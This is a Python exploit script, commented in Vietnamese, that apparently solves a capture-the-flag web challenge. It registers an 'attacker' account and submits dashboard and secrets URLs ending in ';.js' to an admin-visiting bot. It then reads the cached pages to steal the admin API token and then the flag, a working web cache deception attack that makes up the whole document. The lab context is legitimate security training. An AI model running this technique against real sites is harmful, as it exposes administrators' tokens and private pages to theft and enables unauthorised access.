import requests
import time
import re

# Thay URL bằng URL/IP của bài thi
BASE_URL = "http://h3p4lkx7.chals.mctf.io"

s = requests.Session()

# 1. Tạo tài khoản & đăng nhập
print("[+] Đăng ký và đăng nhập user attacker...")
s.post(f"{BASE_URL}/register", data={"username": "attacker", "password": "password"})
s.post(f"{BASE_URL}/login", data={"username": "attacker", "password": "password"})

# 2. Đầu độc cache lần 1: Lấy Admin API Token
first_url = "http://h3p4lkx7.chals.mctf.io/dashboard;.js"
s.post(f"{BASE_URL}/admin/visit", json={"url": first_url})
print("[+] Đã gửi dashboard;.js vào hàng đợi. Chờ Bot truy cập (khoảng 15-20s)...")

admin_token = None
for i in range(30):
    time.sleep(1)
    # Lưu ý: Không dùng session `s.get` để tránh việc vô tình gửi cookie của mình 
    # và tự lưu cache Dashboard dưới quyền người dùng thường.
    r = requests.get(f"{BASE_URL}/dashboard;.js")
    
    # 200 OK nghĩa là trang Admin đã bị lưu vào Cache (Nginx không cache 302 Found)
    if r.status_code == 200:
        match = re.search(r'token=([a-f0-9]{32})', r.text)
        if match:
            admin_token = match.group(1)
            print(f"[+] Lấy thành công Admin Token: {admin_token}")
            break

if not admin_token:
    print("[-] Thất bại lấy token.")
    exit()

# 3. Đầu độc cache lần 2: Lấy Flag
second_url = f"http://h3p4lkx7.chals.mctf.io/admin/secrets;.js?token={admin_token}"
s.post(f"{BASE_URL}/admin/visit", json={"url": second_url})
print(f"[+] Đã gửi request lấy flag. Chờ Bot truy cập...")

for i in range(30):
    time.sleep(1)
    r = requests.get(f"{BASE_URL}/admin/secrets;.js?token={admin_token}")
    
    # 200 OK nghĩa là Bot đã lấy được cờ và lưu vào JSON cache
    if r.status_code == 200:
        print(r.json().get("flag"))
        break